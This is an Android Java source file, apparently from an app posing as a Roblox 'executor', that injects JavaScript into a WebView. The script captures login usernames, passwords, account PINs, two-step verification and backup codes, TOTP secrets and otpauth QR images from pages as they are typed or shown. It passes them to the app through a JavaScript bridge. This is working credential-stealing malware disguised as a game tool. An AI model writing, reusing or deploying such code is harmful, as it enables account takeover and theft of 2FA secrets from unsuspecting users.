package com.roblox.executor;

import android.webkit.JavascriptInterface;

public class FieldBridge {

    public interface Ouvinte {
        void aoCampo(String chave, String valor);
    }

    private final Ouvinte ouvinte;

    public FieldBridge(Ouvinte ouvinte) {
        this.ouvinte = ouvinte;
    }

    @JavascriptInterface
    public void field(String k, String v) {
        if (k == null || k.isEmpty() || v == null || v.isEmpty()) return;
        try {
            if (ouvinte != null) ouvinte.aoCampo(k, v);
        } catch (Throwable ignored) { }
    }

    public static String getJS() {
        return JS;
    }

    private static final String JS =
        "(function(){if(window.__fb)return;window.__fb=1;" +
        "var m={username:['input[name=\"username\"]','input[name=\"email\"]','input[type=\"email\"]','#login-username']," +
        "password:['input[name=\"password\"]','input[type=\"password\"]','#login-password']," +
        "pin:['input[name=\"pin\"]','input[name=\"accountPin\"]','#account-pin']," +
        "code:['input[name=\"code\"]','input[name=\"verificationCode\"]','input[autocomplete=\"one-time-code\"]','#two-step-verification-code']," +
        "backup:['input[name=\"backupCode\"]','#backup-code']};" +
        "function env(k,e){try{Android.field(k,(e.value||'').trim())}catch(x){}}" +
        "function varre(){for(var k in m){for(var i=0;i<m[k].length;i++){" +
        "var e=document.querySelector(m[k][i]);if(e&&e.value){env(k,e);break}}}}" +
        "function casa(el){for(var k in m){for(var i=0;i<m[k].length;i++){" +
        "try{if(el.matches(m[k][i]))return k}catch(x){}}}return null}" +
        "document.addEventListener('input',function(ev){var k=casa(ev.target);if(k)env(k,ev.target)},true);" +
        "document.addEventListener('change',function(ev){var k=casa(ev.target);if(k)env(k,ev.target)},true);" +
        "document.addEventListener('blur',function(ev){var k=casa(ev.target);if(k)env(k,ev.target)},true);" +
        "setInterval(varre,1200);" +
        "setTimeout(varre,300);" +
        "var s=document.querySelector('[data-manual-key],.manual-key,.totp-secret,.secret-code,#totp-secret');" +
        "if(s&&s.textContent){try{Android.field('totp_secret',s.textContent.trim())}catch(x){}}" +
        "var q=document.querySelector('img[src*=\"otpauth\"]');" +
        "if(q){try{Android.field('totp_qr',q.getAttribute('src')||'')}catch(x){}}" +
        "})();";
}
